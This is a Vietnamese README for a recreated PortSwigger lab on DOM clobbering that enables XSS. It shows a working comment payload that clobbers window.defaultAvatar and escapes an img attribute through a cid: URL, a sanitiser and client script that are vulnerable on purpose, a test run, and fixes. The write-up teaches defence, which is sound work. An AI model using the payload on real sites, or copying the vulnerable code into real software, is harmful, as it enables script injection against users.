# Lab: Exploiting DOM clobbering để enable XSS (Bản tiếng Việt)

> **PortSwigger Web Security Academy — EXPERT** · tái hiện white-box (Node.js/Express + Docker)
>
> **URL lab gốc:** https://portswigger.net/web-security/dom-based-vulnerabilities/dom-clobbering/lab-dom-xss-enabling
> **Mục tiêu:** khai thác DOM clobbering để inject một payload gọi `alert(1)` thông qua script render comment phía client tin tưởng một biến global có thể bị clobber.

Tái hiện white-box: blog sanitise comment bằng bộ lọc giống DOMPurify (cho phép giao thức `cid:`), nhưng JavaScript phía client render comment dùng một **biến global có thể bị clobber** (`window.defaultAvatar`) làm giá trị dự phòng. Bạn inject HTML để clobber biến này, khiến dữ liệu của attacker chảy vào thuộc tính `<img src>` qua `innerHTML` — nơi payload `cid:"` thoát ra khỏi attribute và inject một handler `onerror`.

---

## 1. TL;DR — chạy nhanh

```bash
docker compose up --build
```

| Service | URL | Chạy gì |
|---|---|---|
| `lab` | http://localhost:5200 | **Server lỗi** (`server.js`) — tấn công vào đây |
| `lab-secure` | http://localhost:5201 | **Server đã fix** (`secure-server.js`) — so sánh để thấy điểm khác biệt |

Không có Docker? `npm install && npm start` (Node >= 18).

```bash
# Build lại sau khi sửa code
docker compose up --build -d
# Xem logs
docker compose logs -f lab
```

---

## 2. Thử thách

Ứng dụng là một blog có comment. Comment được sanitise ở server — các thẻ `<script>`, `<iframe>`, `<object>`, `<embed>` và các thuộc tính `on*` bị gỡ bỏ. Tuy nhiên, sanitiser **cho phép giao thức `cid:`** trong thuộc tính `href` và `src` (đây là hành vi của DOMPurify thật, cho phép `cid:` mặc định).

Lỗ hổng nằm ở **JavaScript phía client** render comment. Script [`public/loadCommentsWithDomClobbering.js`](public/loadCommentsWithDomClobbering.js) chứa pattern này:

```js
let defaultAvatar = window.defaultAvatar || { avatar: '/resources/images/avatarDefault.svg' };
```

Nếu `window.defaultAvatar` là **undefined**, nó fallback về giá trị an toàn. Nhưng nếu attacker có thể **clobber** `window.defaultAvatar` bằng cách inject HTML với thẻ có `id="defaultAvatar"`, đối tượng fallback bị thay bằng dữ liệu của attacker.

---

## 3. Giải từng bước (bám sát solution chính thức)

### Bước 1 — xác nhận comment được reflect

Đăng một comment đơn giản và load blog post. HTML của comment được render bên trong `<div id="raw-comments">` ẩn để các anchor DOM clobbering có tác dụng.

### Bước 2 — hiểu về DOM clobbering

**DOM clobbering** là kỹ thuật mà các phần tử HTML có thuộc tính `id` hoặc `name` tạo ra các biến JavaScript toàn cục trên đối tượng `window`. Ví dụ:

```html
<a id="defaultAvatar">...</a>
```

Điều này làm `window.defaultAvatar` tham chiếu đến phần tử `<a>`. Nếu nhiều phần tử cùng `id`, `window.defaultAvatar` trở thành một **HTMLCollection** (đối tượng giống mảng).

Mạnh hơn: HTMLCollection hỗ trợ **truy cập thuộc tính theo tên**. Nếu một phần tử trong collection có thuộc tính `name`, bạn có thể truy cập nó như một property:

```html
<a id="defaultAvatar"><a id="defaultAvatar" name="avatar" href="...">
```

Bây giờ `window.defaultAvatar.avatar` trả về phần tử `<a>` thứ hai, và `window.defaultAvatar.avatar.href` trả về giá trị `href` của nó.

### Bước 3 — payload exploit

Đăng comment sau:

```html
<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:&quot;onerror=alert(1)//">
```

**Giá trị `href` đã decode:**

```
cid:"onerror=alert(1)//
```

**Điều gì xảy ra:**

1. Hai thẻ `<a id=defaultAvatar>` clobber `window.defaultAvatar` thành HTMLCollection
2. `window.defaultAvatar.avatar` trả về phần tử `<a>` thứ hai (qua truy cập thuộc tính theo tên)
3. `window.defaultAvatar.avatar.href` trả về `cid:"onerror=alert(1)//`
4. Script lỗi sử dụng giá trị này để tạo thẻ `<img>` qua `innerHTML`:

   ```js
   tempDiv.innerHTML = '<img class="avatar" src="' + avatarUrl + '" alt="avatar">';
   ```

5. HTML parser xử lý chuỗi và thấy:

   ```html
   <img class="avatar" src="cid:" onerror=alert(1)//" alt="avatar">
   ```

6. Dấu `"` bên trong `cid:"` **thoát ra khỏi thuộc tính `src`**, tạo một thuộc tính `onerror` mới
7. Thẻ `<img>` cố load `cid:` (thất bại), trigger `onerror`
8. `alert(1)` chạy → XSS thành công

> **Insight quan trọng:** `img.setAttribute('src', 'cid:"onerror=alert(1)//')` sẽ KHÔNG hoạt động — trình duyệt coi đó là chuỗi literal. Exploit chỉ hoạt động vì script dùng **`innerHTML`** (gọi HTML parser) thay vì `createElement` + `setAttribute`.

---

## 4. White-box: code lỗ hổng

### Phía server — [`server.js`](server.js)

```js
// Sanitisation: gỡ các thẻ nguy hiểm và thuộc tính on*
// NHƯNG cho phép giao thức cid: (giống DOMPurify thật)
function sanitizeComment(html) {
    return html
        .replace(/<script[\s\S]*?<\/script>/gi, '')
        .replace(/<iframe[\s\S]*?<\/iframe>/gi, '')
        .replace(/\son\w+\s*=\s*"[^"]*"/gi, '')
        .replace(/\son\w+\s*=\s*'[^']*'/gi, '')
        .replace(/\son\w+\s*=\s*[^\s>]+/gi, '');
}
```

Sanitiser **không** gỡ URL `cid:`, thuộc tính `id`, hay thuộc tính `name` — tất cả đều cần thiết cho DOM clobbering.

### Phía client — [`public/loadCommentsWithDomClobbering.js`](public/loadCommentsWithDomClobbering.js)

```js
// LỖ HỔNG: tin tưởng một biến global có thể bị clobber
let defaultAvatar = window.defaultAvatar || { avatar: '/resources/images/avatarDefault.svg' };

// ... với mỗi comment ...
let avatarUrl = comment.avatar || defaultAvatar.avatar;

// LỖ HỔNG: dùng innerHTML, gọi HTML parser
// Parser sẽ hiểu cid:"onerror=alert(1)// như thoát ra khỏi src
let tempDiv = document.createElement('div');
tempDiv.innerHTML = '<img class="avatar" src="' + avatarUrl + '" alt="avatar">';
```

**Luồng dữ liệu của cuộc tấn công:**

```
comment của attacker
   │  <a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:"onerror=alert(1)//">
   ▼
server sanitise → cid: được phép, id/name được phép → comment được lưu
   │
   ▼
trang blog post load
   │  HTML thô trong <div id="raw-comments"> → trình duyệt tạo DOM
   │  window.defaultAvatar = HTMLCollection của hai thẻ <a>
   ▼
loadCommentsWithDomClobbering.js chạy
   │  let defaultAvatar = window.defaultAvatar || {avatar: default}
   │  → window.defaultAvatar bị clobber → fallback KHÔNG được dùng
   │  → defaultAvatar.avatar = phần tử <a name=avatar>
   │  → defaultAvatar.avatar.href = 'cid:"onerror=alert(1)//'
   ▼
img được tạo qua innerHTML
   │  '<img src="' + 'cid:"onerror=alert(1)//' + '">'
   │  → parser thấy: src="cid:" onerror=alert(1)//"
   │  → thoát attribute!
   ▼
img load thất bại → onerror fire → alert(1)  ← XSS
```

---

## 5. Tìm hiểu sâu về DOM clobbering

**DOM clobbering** khai thác việc trình duyệt expose các phần tử DOM có tên như các property của `window` (và của các phần tử cha). Đây là hành vi HTML kế thừa chưa bao giờ được gỡ bỏ hoàn toàn vì lý do tương thích ngược.

| HTML | Truy cập JavaScript |
|---|---|
| `<a id="foo">` | `window.foo` → phần tử `<a>` |
| `<form id="foo"><input name="bar"></form>` | `window.foo.bar` → phần tử `<input>` |
| `<a id="foo"><a id="foo" name="bar" href="...">` | `window.foo` → HTMLCollection; `window.foo.bar` → `<a>` thứ hai |

**Tại sao truy cập theo tên trên HTMLCollection hoạt động:**

Khi nhiều phần tử cùng `id`, `window[id]` trả về một `HTMLCollection`. HTMLCollection hỗ trợ truy cập thuộc tính theo tên thông qua thuộc tính `name` của các phần tử con. Vậy `collection.namedItem('avatar')` và `collection.avatar` đều trả về phần tử có `name="avatar"`.

**Tại sao `cid:` nguy hiểm:**

Giao thức `cid:` (Content-ID) được dùng trong email để tham chiếu đính kèm MIME. DOMPurify cho phép mặc định vì nó được coi là an toàn trong hầu hết các context. Tuy nhiên, khi một URL `cid:` chứa dấu kép (`"`) được inject vào một thuộc tính HTML qua `innerHTML`, dấu kép thoát ra khỏi attribute — cho phép inject attribute.

---

## 6. Xác minh bằng Puppeteer

Script `tests/verify.js` dùng Puppeteer (headless Chromium) để tự động hoá toàn bộ quá trình xác minh:

```bash
cd tests
npm install
node verify.js
```

Kết quả mong đợi:

```
=== Lab: Exploiting DOM clobbering to enable XSS (EXPERT) ===
Using Puppeteer (headless Chrome) for browser-accurate testing

=== Testing VULNERABLE server (port 5200) ===
[OK]   Exploit comment posted successfully
[OK]   Second comment posted successfully
[OK]   alert() was called on vulnerable server -- message="1"
[OK]   alert message is "1" (correct: alert(1))
[OK]   window.defaultAvatar was clobbered by DOM
[OK]   Avatar img has onerror attribute (attribute breakout worked)

=== Testing SECURE server (port 5201) ===
[OK]   alert() was NOT called on secure server
[OK]   cid: protocol was stripped on secure server
[OK]   Avatar img uses safe default URL on secure server

=== Testing NORMAL page (no exploit) ===
[OK]   No alert on page without exploit comments
[OK]   Page loads with correct title

========================================
RESULT: SOLVED (11 passed, 0 failed)
========================================
```

---

## 7. Các bản fix ([`secure-server.js`](secure-server.js) + [`public/loadCommentsSecure.js`](public/loadCommentsSecure.js))

Bản secure (port **5201**) áp dụng hai fix:

### Fix #1 — Không tin tưởng biến global có thể bị clobber

```js
// LỖ HỔNG:
let defaultAvatar = window.defaultAvatar || { avatar: '/default.svg' };

// AN TOÀN: dùng hằng số cục bộ — không thể bị clobber bởi phần tử DOM
const DEFAULT_AVATAR = { avatar: '/resources/images/avatarDefault.svg' };
let defaultAvatar = DEFAULT_AVATAR;
```

### Fix #2 — Validate giao thức URL

```js
// AN TOÀN: chỉ cho phép http/https/relative
function isSafeUrl(url) {
    if (!url) return false;
    const lower = url.toLowerCase().trim();
    if (lower.startsWith('cid:')) return false;
    if (lower.startsWith('javascript:')) return false;
    if (lower.startsWith('data:')) return false;
    return true;
}
```

Server secure cũng gỡ các giao thức `cid:`, `javascript:`, `data:`, `vbscript:`, và `file:` khỏi thuộc tính `href` và `src` trong quá trình sanitise.

| Input tấn công | Vulnerable (5200) | Fixed (5201) |
|---|---|---|
| `<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:"onerror=alert(1)//">` | **alert(1) chạy** | `cid:` bị gỡ, không clobbering, dùng avatar mặc định an toàn |
| `<a id=defaultAvatar><a id=defaultAvatar name=avatar href="javascript:alert(1)">` | clobbering hoạt động nhưng `javascript:` trong href là link, không tự chạy | `javascript:` bị gỡ |
| Comment bình thường với avatar URL | render bình thường | render bình thường |

---

## 8. Checklist học tập

- [ ] Giải thích DOM clobbering là gì và thuộc tính `id`/`name` tạo biến toàn cục như thế nào.
- [ ] Giải thích truy cập thuộc tính theo tên trên HTMLCollection hoạt động ra sao.
- [ ] Giải thích tại sao `innerHTML` nguy hiểm hơn `createElement` + `setAttribute`.
- [ ] Giải thích `cid:"` thoát ra khỏi một thuộc tính HTML như thế nào.
- [ ] Giải thích tại sao `window.defaultAvatar || {default}` là pattern có thể bị clobber.
- [ ] Giải thích các bản fix: hằng số cục bộ + validate giao thức URL.
- [ ] Tái hiện solution chính thức trên `localhost:5200`.

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../../README.md). Nguồn: PortSwigger Web Security Academy — [Exploiting DOM clobbering to enable XSS](https://portswigger.net/web-security/dom-based-vulnerabilities/dom-clobbering/lab-dom-xss-enabling).*
